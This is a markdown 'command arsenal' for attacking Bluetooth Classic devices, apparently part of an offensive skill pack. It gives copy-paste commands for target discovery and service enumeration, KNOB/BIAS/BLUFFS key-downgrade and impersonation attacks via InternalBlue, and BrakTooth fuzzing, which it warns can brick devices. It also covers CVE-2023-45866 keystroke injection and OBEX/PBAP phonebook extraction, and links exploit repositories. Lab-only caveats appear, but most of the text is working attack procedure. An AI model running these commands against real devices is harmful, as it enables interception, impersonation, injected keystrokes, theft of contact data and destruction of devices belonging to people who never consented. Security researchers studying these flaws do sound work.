# Bluetooth Classic (BR/EDR) Command Arsenal — `godmode-bluetooth-classic`

Exhaustive, copy-paste set for BR/EDR discovery, SDP enumeration, pairing/authentication attacks (KNOB/BIAS/BLUFFS), BlueBorne-class triage, BrakTooth fuzzing, HID injection, and RFCOMM/OBEX/PBAP abuse. Authorized/owned-lab targets only; never attack vehicles/PoS/medical gear outside a lab. `SKILL.md` holds the curated subset and CVE map — this file is the long tail. BR/EDR passive sniffing is impractical (fast AFH); leverage comes from **active** LMP-layer control (InternalBlue on Broadcom/Cypress) and profile/stack attacks.

Legend: `hci0` = local adapter, `<BDA>` = target BD_ADDR, `<CH>` = RFCOMM channel.

---

## 0. Hardware notes (what each attack needs)

| Attack | Hardware required |
|---|---|
| Discovery / SDP / l2ping / RFCOMM / OBEX | any BlueZ USB dongle |
| Piconet/LAP survey | **Ubertooth One** |
| KNOB / BIAS / BLUFFS (LMP entropy & session-key control) | **InternalBlue-supported** Broadcom/Cypress chip (e.g. Raspberry Pi 3/4 internal, Nexus 5, CYW920819) — a stock dongle **cannot** rewrite entropy negotiation |
| BrakTooth fuzzing | ESP32 dev board + ASSET Group firmware |
| HID injection (CVE-2023-45866) | any BlueZ adapter that can present a HID peripheral profile |

```bash
sudo hciconfig -a                     # adapter chipset/firmware (decides InternalBlue support)
sudo hciconfig hci0 up
sudo rfkill unblock bluetooth
```

## 1. Discovery & fingerprinting

```bash
sudo hcitool inq                      # BD_ADDR + clock offset + class-of-device
sudo hcitool scan --flush             # BD_ADDR + name
sudo hcitool info <BDA>               # features, LMP version, manufacturer
sudo bluetoothctl                     # > scan on ; > devices ; > info <BDA>
sudo btmgmt find                      # mgmt-API discovery (LE + BR/EDR)
sudo l2ping -c 5 <BDA>                # liveness / reachability of a known BD_ADDR

# class-of-device decode tells you device type (phone/audio/peripheral/PoS/wearable)
# non-discoverable devices still answer if you know the BD_ADDR: upper 24 bits = vendor OUI
# sweep the lower 24 bits, or recover LAPs passively with Ubertooth:
ubertooth-rx                          # survey piconets / LAPs (lower address part) in range
ubertooth-scan                        # attempt BD_ADDR + clock recovery for found LAPs
```

## 2. SDP service enumeration (the attack surface)

```bash
sudo sdptool browse <BDA>             # all services, protocols, RFCOMM channels
sudo sdptool records <BDA>            # raw SDP records
sudo sdptool search HID <BDA>         # specific profile (HID/OBEX/PBAP/HFP/A2DP/SPP/PAN)
sudo sdptool browse --tree <BDA>      # nested view
```

Map each service to a profile → attack path: **RFCOMM/SPP** (serial), **OBEX** (file push/pull), **PBAP** (phonebook), **HFP/HSP** (audio/call), **A2DP** (audio), **HID** (keyboard/mouse → host control), **PAN** (networking).

## 3. Pairing / authentication attacks (InternalBlue-driven)

```bash
# InternalBlue: patch/inspect Broadcom/Cypress BT firmware, hook LMP from the host
sudo python3 -m internalblue.cli      # interactive: readmem/writemem, LMP hooks, log
#   -> required for KNOB (rewrite entropy negotiation), BIAS (role/legacy-auth control),
#      and BLUFFS (force low session-key entropy / key reuse across sessions)

# KNOB (CVE-2019-9506): force encryption key entropy to 1 byte -> brute-force offline
#   1. MitM at LMP during (re)connection/encryption setup
#   2. rewrite LMP_encryption_key_size_req to min (1)
#   3. both endpoints accept -> brute the 1-byte key -> decrypt/inject
#   KNOB PoC toolkit: https://github.com/francozappa/knob

# BIAS (CVE-2020-10135): impersonate a bonded device WITHOUT the link key
#   spoof the victim's BD_ADDR, choose master/slave role, drive the legacy-auth path,
#   complete authentication without the link key; chain KNOB for a weak session key.
#   BIAS PoC: https://github.com/francozappa/bias

# BLUFFS (CVE-2023-24023): break forward/future secrecy by forcing a predictable, reusable
#   session key. Six attacks; MitM forces short key length during session establishment,
#   derives the same key across sessions -> brute weakened key -> impersonation/MitM.
#   PoC + paper: https://github.com/francozappa/bluffs
```

## 4. Session/entropy inspection (prove the downgrade)

```bash
# with InternalBlue hooks, log the negotiated encryption key size (KNOB/BLUFFS evidence)
# inside internalblue.cli: trace LMP_encryption_key_size_req / _accept exchanges
# report screenshot: negotiated entropy dropping to 1 (KNOB) or <7 octets (BLUFFS)
```

## 5. BlueBorne-class triage (2017, unpatched/legacy stacks)

```bash
# Armis BlueBorne scanner (identify exposed stacks by fingerprint)
git clone https://github.com/ArmisSecurity/blueborne
# CVE-2017-1000251 (Linux L2CAP RCE), -1000250 (BlueZ SDP info-leak),
# -0781/0782 (Android RCE), -0783 (Android PAN MitM), -0785 (Android SDP leak),
# -8628 (Windows MitM), -14315 (iOS LEAP RCE)
sdptool browse <BDA>                  # SDP info-leak surface (CVE-2017-0785 / 1000250)
# run PoCs only against devices whose patch level predates the fix, in a lab
```

## 6. BrakTooth fuzzing (2021 — LAB ONLY, bricks devices)

```bash
# ASSET Group ESP32-based LMP/baseband fuzzer; crashes/deadlocks/RCE across many SoCs
git clone https://github.com/Matheus-Garbelini/braktooth_esp32_bluetooth_classic_attacks
# flash the ESP32 firmware, then run the host driver against a LAB target:
sudo python3 ./wdissector/... --target <BDA>     # per-CVE PoC; see repo README
# NEVER against vehicles/PoS/IoT you cannot afford to permanently hang
```

## 7. HID injection (CVE-2023-45866 "Hi, My Name Is Keyboard")

```bash
# Unauthenticated peripheral-role HID device pairs without confirmation -> inject keystrokes.
# Marc Newlin's PoC repo (released Jan 2024; write-up in skysafe/reblog/cve-2023-45866):
git clone https://github.com/marcnewlin/hi_my_name_is_keyboard && cd hi_my_name_is_keyboard
# requirements: Linux + a normal BlueZ adapter (its README installs bluez-tools, pydbus, bdaddr)
./keystroke-injection-android-linux.py -i hci1 -t <TARGET_BDA>   # Android/Linux: 10 s of Tab keypresses
./keystroke-injection-macos.py -i hci1 -t <TARGET_BDA> -k <PAIRED_MAGIC_KEYBOARD_BDA>   # macOS (also an iOS script)
# SAFE PoC: inject ONE harmless sequence (open a benign dialog) on an AUTHORIZED host only
```

## 8. RFCOMM / OBEX / PBAP abuse

```bash
# open an RFCOMM/SPP channel to a vendor serial service
sudo rfcomm connect hci0 <BDA> <CH>             # CH from sdptool browse
# OBEX file push/pull (bluesnarf-class on legacy/weak-auth devices)
obexftp -b <BDA> -B <CH> -l                     # list remote files
obexftp -b <BDA> -B <CH> -g telecom/pb.vcf      # pull phonebook (PBAP/OBEX)
bluetooth-sendto --device=<BDA> file            # OBEX push
# PBAP phonebook/call-log exfil from vulnerable car kits / phones
```

---

## Tool index

- BlueZ (hcitool/bluetoothctl/sdptool/rfcomm/l2ping) — https://www.bluez.org/
- Ubertooth — https://github.com/greatscottgadgets/ubertooth
- InternalBlue — https://github.com/seemoo-lab/internalblue
- KNOB PoC — https://github.com/francozappa/knob ; BIAS PoC — https://github.com/francozappa/bias ; BLUFFS PoC — https://github.com/francozappa/bluffs
- BlueBorne scanner — https://github.com/ArmisSecurity/blueborne
- BrakTooth — https://github.com/Matheus-Garbelini/braktooth_esp32_bluetooth_classic_attacks
- CVE-2023-45866 write-up — https://github.com/skysafe/reblog/tree/main/cve-2023-45866 ; PoC scripts — https://github.com/marcnewlin/hi_my_name_is_keyboard
- obexftp — https://github.com/openobex/obexftp
